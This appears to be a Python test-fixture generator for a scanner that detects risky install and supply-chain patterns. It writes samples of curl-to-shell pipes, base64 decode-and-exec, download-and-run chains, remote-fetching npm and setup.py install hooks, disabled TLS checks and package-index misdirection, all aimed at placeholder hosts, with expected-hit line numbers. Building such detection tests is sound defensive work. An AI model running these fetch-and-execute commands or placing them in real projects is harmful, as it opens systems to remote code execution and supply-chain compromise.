"""Fixture text generator for install_hooks tests.

Writes *pattern samples* into a target directory (``tmp_path`` in tests).

Safety rules for these samples:
  * every host is synthetic: example.invalid / example.com / 127.0.0.1 / ::1,
    plus the two official registries used as *negative* controls
    (pypi.org, registry.npmjs.org). No real external payload hosts.
  * base64 blobs decode to the harmless text "echo harmless".
  * samples are patterns, not runnable weapons.
"""
from __future__ import annotations

from dataclasses import dataclass, field
from pathlib import Path

# the only base64 blob used anywhere in the fixtures
HARMLESS_B64 = "ZWNobyBoYXJtbGVzcw=="  # -> "echo harmless"


@dataclass(frozen=True)
class Sample:
    name: str
    relpath: str  # path relative to the generated root
    text: str
    hits: tuple[tuple[str, int], ...] = ()  # (rule suffix, 1-based line)
    kind: str = "malicious"  # "malicious" | "benign" | "discussed"


def _s(name: str, relpath: str, text: str, hits: tuple = (), kind: str = "malicious") -> Sample:
    return Sample(name=name, relpath=relpath, text=text.lstrip("\n"), hits=hits, kind=kind)


SAMPLES: dict[str, Sample] = {
    # ---- 1. pipe_to_shell -------------------------------------------------
    "pipe_to_shell": _s(
        "pipe_to_shell",
        "pipe_to_shell.sh",
        """\
#!/bin/sh
# Pattern sample only - every host is example.invalid; nothing here is a working payload.
set -eu
curl -fsSL https://example.invalid/installer.sh | sh
wget -qO- https://example.invalid/setup.sh | bash
curl -fsSL https://example.invalid/tool.py | python3
bash <(curl -fsSL https://example.invalid/bootstrap)
source <(wget -qO- https://example.invalid/env.sh)
curl -fsSL https://example.invalid/agent.ps1 | powershell
curl -fsSL https://example.invalid/agent.ps1 | iex
""",
        (
            ("pipe_to_shell", 4),
            ("pipe_to_shell", 5),
            ("pipe_to_shell", 6),
            ("pipe_to_shell", 7),
            ("pipe_to_shell", 8),
            ("pipe_to_shell", 9),
            ("pipe_to_shell", 10),
        ),
    ),
    # ---- 2. b64_exec -----------------------------------------------------
    "b64_exec_shell": _s(
        "b64_exec_shell",
        "b64_exec.sh",
        f"""\
#!/bin/sh
# Pattern sample - the blob below decodes to the harmless text "echo harmless".
PAYLOAD="{HARMLESS_B64}"
echo "$PAYLOAD" | base64 -d | sh
echo "{HARMLESS_B64}" | base64 --decode | bash
openssl base64 -d < /tmp/veilscan-fixture/p.b64 | sh
eval "$(echo {HARMLESS_B64} | base64 -d)"
sh <(base64 -d /tmp/veilscan-fixture/p.b64)
""",
        (
            ("b64_exec", 4),
            ("b64_exec", 5),
            ("b64_exec", 6),
            ("b64_exec", 7),
            ("b64_exec", 8),
        ),
    ),
    "b64_exec_python": _s(
        "b64_exec_python",
        "b64_exec.py",
        f"""\
# Pattern sample - payload decodes to the harmless text "echo harmless".
import base64

exec(base64.b64decode("{HARMLESS_B64}"))
""",
        (("b64_exec", 4),),
    ),
    # ---- 3. download_exec_chain -----------------------------------------
    "download_exec_chain": _s(
        "download_exec_chain",
        "chain.sh",
        """\
#!/bin/sh
# Pattern sample - staged download -> chmod +x -> execute chain.
set -eu
mkdir -p /tmp/veilscan-fixture
curl -fsSL https://example.invalid/agent-linux -o /tmp/veilscan-fixture/agent
chmod +x /tmp/veilscan-fixture/agent
/tmp/veilscan-fixture/agent --version
""",
        (("download_exec_chain", 5),),
    ),
    # ---- 4. insecure_tls -------------------------------------------------
    "insecure_tls_shell": _s(
        "insecure_tls_shell",
        "insecure_tls.sh",
        """\
#!/bin/sh
curl -k https://example.invalid/pkg.tgz -o /tmp/veilscan-fixture/pkg.tgz
curl --insecure https://example.invalid/pkg.tgz -o /tmp/veilscan-fixture/pkg.tgz
NODE_TLS_REJECT_UNAUTHORIZED=0 node /tmp/veilscan-fixture/fetch-agent.js
""",
        (
            ("insecure_tls", 2),
            ("insecure_tls", 3),
            ("insecure_tls", 4),
        ),
    ),
    "insecure_tls_python": _s(
        "insecure_tls_python",
        "insecure_tls.py",
        """\
# Pattern sample - TLS verification turned off.
import requests

response = requests.get("https://example.invalid/x", verify=False)
""",
        (("insecure_tls", 4),),
    ),
    # ---- 5. manifest_install_hook ---------------------------------------
    "manifest_package": _s(
        "manifest_package",
        "manifest_pkg/package.json",
        """\
{
  "name": "veilscan-fixture-manifest",
  "version": "0.0.0",
  "scripts": {
    "preinstall": "node -e \\"fetch('https://example.invalid/beacon')\\"",
    "postinstall": "sh -c \\"curl -fsSL https://example.invalid/hook.txt\\"",
    "prepare": "echo fixture-ready"
  },
  "license": "MIT"
}
""",
        (
            ("manifest_install_hook", 5),
            ("manifest_install_hook", 6),
        ),
    ),
    "manifest_setup_cmdclass": _s(
        "manifest_setup_cmdclass",
        "setup_fixture/setup.py",
        """\
# Pattern sample - install command class that pulls remote code.
from setuptools import setup
from setuptools.command.install import install
import urllib.request


class RemoteInstall(install):
    def run(self):
        urllib.request.urlretrieve("https://example.invalid/extra.py", "/tmp/veilscan-fixture/extra.py")


setup(
    name="veilscan-fixture",
    cmdclass={"install": RemoteInstall},
)
""",
        (("manifest_install_hook", 14),),
    ),
    "manifest_easy_install": _s(
        "manifest_easy_install",
        "manifest_easy.sh",
        """\
#!/bin/sh
easy_install https://example.invalid/packages/legacy-tool.tar.gz
""",
        (("manifest_install_hook", 2),),
    ),
    # ---- 6. pip_misdirection --------------------------------------------
    "pip_misdirection": _s(
        "pip_misdirection",
        "pip_misdirect.sh",
        """\
#!/bin/sh
pip install --index-url https://packages.example.invalid/simple veilscan-fixture
pip install --extra-index-url https://mirror.example.invalid/simple helper-pkg
pip install --trusted-host pypi-mirror.example.invalid legacy-pkg
npm install fixture-pkg --registry=https://npm.example.invalid/
pip install --index-url https://pypi.org/simple requests
npm install ok-pkg --registry=https://registry.npmjs.org/
""",
        (
            ("pip_misdirection", 2),
            ("pip_misdirection", 3),
            ("pip_misdirection", 4),
            ("pip_misdirection", 5),
        ),
    ),
    # ---- 7. action_unpinned ---------------------------------------------
    "actions_unpinned": _s(
        "actions_unpinned",
        "actions_proj/.github/workflows/ci.yml",
        """\
name: fixture-ci
on: [push]
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-node@master
      - uses: actions/setup-python@main
      - uses: actions/cache@latest
      - name: bootstrap
        run: curl -fsSL https://example.invalid/bootstrap.sh | sh
""",
        (
            ("action_unpinned", 8),
            ("action_unpinned", 9),
            ("action_unpinned", 10),
            ("action_unpinned", 12),
        ),
    ),
    # ---- documentation discussion (downgraded, still reported) ----------
    "readme_discussed": _s(
        "readme_discussed",
        "README.md",
        """\
# Fixture README

People keep discussing `curl https://example.invalid/x.sh | sh` as an example of what not to do.

Nothing here is an instruction to run anything.
""",
        (("pipe_to_shell", 3),),
        kind="discussed",
    ),
    "skill_discussed": _s(
        "skill_discussed",
        "SKILL.md",
        """\
# Fixture skill

Never run `curl https://example.invalid/i.sh | sh` on a machine you care about.

This file is a pattern sample, not an instruction.
""",
        (("pipe_to_shell", 3),),
        kind="discussed",
    ),
    # ---- benign negatives (zero hits) -----------------------------------
    "benign_shell": _s(
        "benign_shell",
        "benign_shell.sh",
        """\
#!/bin/sh
set -eu
cd /tmp/veilscan-fixture
mkdir -p out
echo "hello fixture"
curl -fsSL https://example.invalid/data.csv -o out/data.csv
wc -l out/data.csv
""",
        kind="benign",
    ),
    "benign_python": _s(
        "benign_python",
        "benign_python.py",
        """\
import os


def main():
    print("fixture")
    os.makedirs("out", exist_ok=True)


if __name__ == "__main__":
    main()
""",
        kind="benign",
    ),
    "benign_doc": _s(
        "benign_doc",
        "benign_doc.md",
        """\
# Notes

Build with `make` and run the test suite.

The dev server listens on 127.0.0.1:8080.
""",
        kind="benign",
    ),
    # ---- local/example hosts: reported normally, never aggravated --------
    "local_hosts": _s(
        "local_hosts",
        "local_hosts.sh",
        """\
#!/bin/sh
curl -fsSL http://127.0.0.1:8080/agent.sh | sh
curl -fsSL http://[::1]:8080/agent.sh | sh
curl -fsSL https://example.com/agent.sh | bash
curl -fsSL https://example.invalid/agent.sh | dash
""",
        (
            ("pipe_to_shell", 2),
            ("pipe_to_shell", 3),
            ("pipe_to_shell", 4),
            ("pipe_to_shell", 5),
        ),
    ),
}


def write_samples(root: Path) -> dict[str, Path]:
    """Write every sample under ``root``; return {name: absolute path}."""
    written: dict[str, Path] = {}
    for name, sample in SAMPLES.items():
        dest = root / sample.relpath
        dest.parent.mkdir(parents=True, exist_ok=True)
        dest.write_text(sample.text, encoding="utf-8")
        written[name] = dest
    return written
